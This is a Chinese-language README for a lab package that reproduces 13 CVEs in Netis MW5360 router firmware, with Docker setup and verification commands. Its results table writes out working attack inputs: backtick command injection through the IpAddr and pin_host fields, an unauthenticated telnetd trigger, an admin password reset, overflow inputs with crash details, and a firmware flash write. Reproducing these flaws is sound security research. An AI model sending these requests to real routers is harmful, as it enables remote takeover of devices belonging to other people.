# Netis Systems MW5360 V1.0.1.7563 漏洞复现交付

本目录是 Netis Systems MW5360 4G LTE Router 固件 V1.0.1.7563 的**公开 CVE 复现交付**：共 **13 条公开 CVE**，全部经严格验证 **PASS**。

同一固件上主动挖掘的 65 条 High/Critical 漏洞（`VULN-mw5360-*`）见 [`docs/README.md`](docs/README.md)。

## 1. 目标软件与固件

- 软件：Netis Systems MW5360（4G LTE Router）
- 版本：V1.0.1.7563
- 固件：`MW5360_V1.0.1.7563.bin`，sha256 `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`
  （rootfs 原样入镜像；`/bin/netis.cgi` 是保留 argv[0] 的 host wrapper，实际执行未改动的
  vendor `/bin/netis.cgi.mips`，MIPS32-LE / uClibc，qemu-mipsel-static 11.1.2）

## 2. 镜像

- 镜像名由 `docker images` 自发现，tag `:1.0.1.7563`（命名空间前缀按脱敏规则不写出）
- digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
- 启动（`docker run -itdP`，无需其它参数）：

```bash
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E ':1\.0\.1\.7563$' | head -1)
docker run -itdP --name mw5360_lab "$IMG"
PORT=$(docker port mw5360_lab 80/tcp | sed 's/.*://')
# 就绪：HEALTHCHECK 5s 间隔；也可用下方请求返回 200 判断
# curl -s --noproxy '*' -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.html
```

## 3. 复现方法

- 目标端口：上述 `docker port` 得到的宿主端口，HTTP 基址 `http://127.0.0.1:$PORT`；本机 HTTP 客户端一律 `--noproxy '*'`（PoC 内使用 `urllib` 的 `ProxyHandler({})`）。
- 主要入口：`/cgi-bin/skk_get.cgi`（读取，`app=` 分派）与 `/cgi-bin/skk_set.cgi`（POST 表单设置）；
  出厂默认 MIB 状态下二者免登录可达（`skk_get` 的 `routerState` 返回 `login_flag=0`）。其余入口见各条报告。
- PoC 约定：环境变量 `REPRO_NONCE` 经 `X-Repro-Nonce` 头带入请求，验证器在抓到的 PCAP 中校验本次 nonce。
- 严格验证（自动抓包 `lo0` + 校验 PCAP 含本次 nonce）：

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
# macOS 上如缺 GNU timeout，可先把垫片目录前置到 PATH：
# export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH
bash $KIT/scripts/repro-verify.sh poc/<id>.py --target http://127.0.0.1:$PORT \
     --cve <ID> --iface lo0 --capture-port $PORT --max-secs 30 --json
```

- 每条 CVE 的静态依据、对照、帧数 / sha256 / nonce 见对应 `REPORT-<ID>.md`。

## 4. 公开 CVE 复现结果（13 条，全部 PASS）

| CVE | 一句话证据 | 帧数 | poc | 报告 | pcap |
|---|---|---|---|---|---|
| CVE-2026-144285 | unauthenticated GET /cgi-bin/bXB0b29sZW5hYmxl.cgi (HTTP 200) started telnetd: TCP/23 LISTEN ['00000000000000000000000000000000:0017 0A'] + 2 telnetd proc; baseline had none; cleartext /cgi-bin/mptoolenable.cgi started nothing; GET /cgi-bin/bmV0Y29yZV9idWlsZGVkXzE5OTk.cgi -> ["SUCCESS"]; GET /cgi-bin/dWkgZXJyb3IgcHJl.cgi -> HTTP 200 after 3.07s and boa.log 'corrupt rootfs'; login_flag=0 | 72 | poc/cve-2026-144285.py | REPORT-CVE-2026-144285.md | evidence/CVE-2026-144285.pcap |
| CVE-2024-48455 | unauthenticated POST /cgi-bin/skk_get.cgi (no Cookie) -> HTTP 200, login_flag=0, 18880-byte JSON with 460 config keys (model=MW5360, nic0Addr=00:e0:4c:81:96:c1, wscPin=06454517, wlanInfo/wanConfList/apnConfigList); same call with a session reports login_flag=1; login-gated update.cgi -> ["133"] without session in that state | 92 | poc/cve-2024-48455.py | REPORT-CVE-2024-48455.md | evidence/CVE-2024-48455.pcap |
| CVE-2024-48457 | unauthenticated POST /cgi-bin/skk_set.cgi with the first-setup replay body (no Cookie) -> ["SUCCESS"]; login.cgi rejected the chosen password before (["21"]) and returned [["SUCCESS", "x3lFc7hIkk8IY25j8IAvcuvpHkE] after; skk_get with that session reports login_flag=1; wrong/old passwords rejected | 112 | poc/cve-2024-48457.py | REPORT-CVE-2024-48457.md | evidence/CVE-2024-48457.pcap |
| CVE-2026-152159 | unauthenticated POST /cgi-bin/skk_set.cgi lan_ip_set=mod lanIpAddr=<404 bytes> crashed netis.cgi: HTTP 200 empty body, boa.log gained './skk_set.cgi(segv_handler+0x40)[0x4071d0]', next request -> ["LOCK"]; control lanIpAddr=192.168.1.1 -> ["SUCCESS"] and no segv; login_flag=0 | 108 | poc/cve-2026-152159.py | REPORT-CVE-2026-152159.md | evidence/CVE-2026-152159.pcap |
| CVE-2026-76071 | unauthenticated POST /cgi-bin/skk_set.cgi ipFilterList=mod destHost=1,0.0.0.0,<115 x B> crashed netis.cgi (sscanf '%d,%[^,],%[^,]' in loop_setTbl 0x41552c): HTTP 200 empty body, boa.log gained './skk_set.cgi(segv_handler+0x40)[0x4071d0]', next request -> ["LOCK"]; control destHost=1,0.0.0.0,1.1.1.1 -> ["SUCCESS"] and no segv; login_flag=0 | 122 | poc/cve-2026-76071.py | REPORT-CVE-2026-76071.md | evidence/CVE-2026-76071.pcap |
| CVE-2026-152158 | unauthenticated GET /cgi-bin/bXB0b29sZW5hYmxl.cgi (HTTP 200) started telnetd: TCP/23 LISTEN ['00000000000000000000000000000000:0017 0A'] + 2 telnetd proc; baseline had none; cleartext /cgi-bin/mptoolenable.cgi started nothing; login_flag=0 | 50 | poc/cve-2026-152158.py | REPORT-CVE-2026-152158.md | evidence/CVE-2026-152158.pcap |
| CVE-2026-152161 | unauth POST /cgi-bin/skk_set.cgi tools_set=1&type=1 with IpAddr=`echo${IFS}PWNED_RV_0284eef51023306465ea84f2>/tmp/mk_RV_0284eef51023306465ea84f2` executed via system(): marker /tmp/mk_RV_0284eef51023306465ea84f2 contains 'PWNED_RV_0284eef51023306465ea84f2'; controls (127.0.0.1 and ';'-payload) created nothing; login_flag=0 | 70 | poc/cve-2026-152161.py | REPORT-CVE-2026-152161.md | evidence/CVE-2026-152161.pcap |
| CVE-2026-152160 | unauth POST /cgi-bin/skk_set.cgi wps_set=ap&wps_mode=pin with pin_host='`echo${IFS}WPSPWN_RV_828dc4b4fb1ec3bc4d351402>/tmp/wpsmk_RV_828dc4b4fb1ec3bc4d351402`' reached RunSystemCmd('iwpriv wlan%d set_mib pin=%s'): marker /tmp/wpsmk_RV_828dc4b4fb1ec3bc4d351402 contains 'WPSPWN_RV_828dc4b4fb1ec3bc4d351402'; benign pin_host and wps_mode=pbc controls created nothing; login_flag=0 | 70 | poc/cve-2026-152160.py | REPORT-CVE-2026-152160.md | evidence/CVE-2026-152160.pcap |
| CVE-2026-136136 | unauthenticated POST skk_set.cgi passwd_set=passwd_set changed the admin password: login.cgi rejected the new password before the write and returned ["SUCCESS", <31-char session>] after it; empty default now rejected; no cookie sent, login_flag=0 | 104 | poc/cve-2026-136136.py | REPORT-CVE-2026-136136.md | evidence/CVE-2026-136136.pcap |
| CVE-2026-76070 | unauthenticated POST /cgi-bin/login.cgi password=<400 b64 chars> crashed netis.cgi in login() (Base64decode into 0x40 stack buffer at fp+0x28, $ra 260 bytes above): boa.log gained './login.cgi(segv_handler+0x40)[0x4071d0]'; control password=base64('abcdef') -> HTTP 200 "[\"21\"]" and no segv; boa alive | 54 | poc/cve-2026-76070.py | REPORT-CVE-2026-76070.md | evidence/CVE-2026-76070.pcap |
| CVE-2026-73673 | unauth multipart POST /cgi-bin/upload_fw.cgi with a file starting 'boot' -> body '["SUCCESS"]["SUCCESS', /dev/mtdblock0 md5 4cace9b1e32d6b51b300c6ea437ba745->dee76445f69b0af04213fd6b5a275957, partition head 'FLASHWRITE_RV_66d8e21bb46a57e840ebea67_012345678'; control (no boot magic) left md5 4cace9b1e32d6b51b300c6ea437ba745; login_flag=0 | 60 | poc/cve-2026-73673.py | REPORT-CVE-2026-73673.md | evidence/CVE-2026-73673.pcap |
| CVE-2026-36539 | unauthenticated POST /cgi-bin/skk_get.cgi (no Cookie) -> HTTP 200, login_flag=0, 18880-byte JSON with 460 config keys (model=MW5360, nic0Addr=00:e0:4c:81:96:c1, wscPin=42214151, wlanInfo/wanConfList/apnConfigList); same call with a session reports login_flag=1; login-gated update.cgi -> ["133"] without session in that state | 130 | poc/cve-2026-36539.py | REPORT-CVE-2026-36539.md | evidence/CVE-2026-36539.pcap |
| CVE-2026-61517 | unauth POST /cgi-bin/skk_set.cgi tools_set=1&type=1 with IpAddr=`echo${IFS}PWNED_RV_55856fa5e8d43a3e66c1da8f>/tmp/mk_RV_55856fa5e8d43a3e66c1da8f` executed via system(): marker /tmp/mk_RV_55856fa5e8d43a3e66c1da8f contains 'PWNED_RV_55856fa5e8d43a3e66c1da8f'; controls (127.0.0.1 and ';'-payload) created nothing; login_flag=0 | 70 | poc/cve-2026-61517.py | REPORT-CVE-2026-61517.md | evidence/CVE-2026-61517.pcap |

## 5. 边界

- 验证均在 qemu-user Docker lab（qemu-mipsel-static 11.1.2；容器只 EXPOSE 80/tcp）完成，**未上真机**；
  容器无 legacy pty、无 CAP_SYS_BOOT。
- lab 内副作用确认（`docker exec` 读 `/proc/net/tcp`、`ps`、`/var/log/boa.log`、`/tmp` 标记文件等）
  只用于 lab 观测，不代表真机上的必要步骤；每条报告 §2/§7 已写明。
- 结论以 `repro-verify.sh` 严格判读为准（`REPRO_VERIFY: PASS` 要求 PCAP 含本次 nonce）；HTTP 200 或空 body 不作为成功依据。
- 本文件只列 PASS 条目；每条 CVE 的详细结论与未测部分以各自报告为准。

## 6. 相关文档

- 公开 CVE 候选检索记录：[`docs/CVE-2026-144285-nvd-candidates.md`](docs/CVE-2026-144285-nvd-candidates.md)
